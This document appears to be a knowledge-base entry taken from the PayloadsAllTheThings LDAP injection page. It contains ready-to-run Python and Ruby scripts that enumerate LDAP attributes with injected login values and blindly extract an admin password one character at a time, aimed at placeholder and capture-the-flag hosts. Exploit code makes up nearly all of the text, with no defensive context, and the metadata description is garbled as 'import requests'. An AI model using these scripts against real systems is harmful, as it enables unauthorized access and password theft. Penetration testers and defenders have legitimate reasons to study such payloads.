---
id: patt-ldap-injection-scripts
name: LDAP Injection — Scripts
description: import requests
tags: [web, payloadsallthethings, ldap, ldapi]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:LDAP Injection/README.md
---

## Scripts

### Discover Valid LDAP Fields

```python
#!/usr/bin/python3
import requests
import string

fields = []
url = 'https://URL.com/'
f = open('dic', 'r')
world = f.read().split('\n')
f.close()

for i in world:
    r = requests.post(url, data = {'login':'*)('+str(i)+'=*))\x00', 'password':'bla'}) #Like (&(login=*)(ITER_VAL=*))\x00)(password=bla))
    if 'TRUE CONDITION' in r.text:
        fields.append(str(i))

print(fields)
```

### Special Blind LDAP Injection

```python
#!/usr/bin/python3
import requests, string
alphabet = string.ascii_letters + string.digits + "_@{}-/()!\"$%=^[]:;"

flag = ""
for i in range(50):
    print("[i] Looking for number " + str(i))
    for char in alphabet:
        r = requests.get("http://ctf.web?action=dir&search=admin*)(password=" + flag + char)
        if ("TRUE CONDITION" in r.text):
            flag += char
            print("[+] Flag: " + flag)
            break
```

Exploitation script by [@noraj](https://github.com/noraj)

```ruby
#!/usr/bin/env ruby
require 'net/http'
alphabet = [*'a'..'z', *'A'..'Z', *'0'..'9'] + '_@{}-/()!"$%=^[]:;'.split('')

flag = ''
(0..50).each do |i|
  puts("[i] Looking for number #{i}")
  alphabet.each do |char|
    r = Net::HTTP.get(URI("http://ctf.web?action=dir&search=admin*)(password=#{flag}#{char}"))
    if /TRUE CONDITION/.match?(r)
      flag += char
      puts("[+] Flag: #{flag}")
      break
    end
  end
end
```
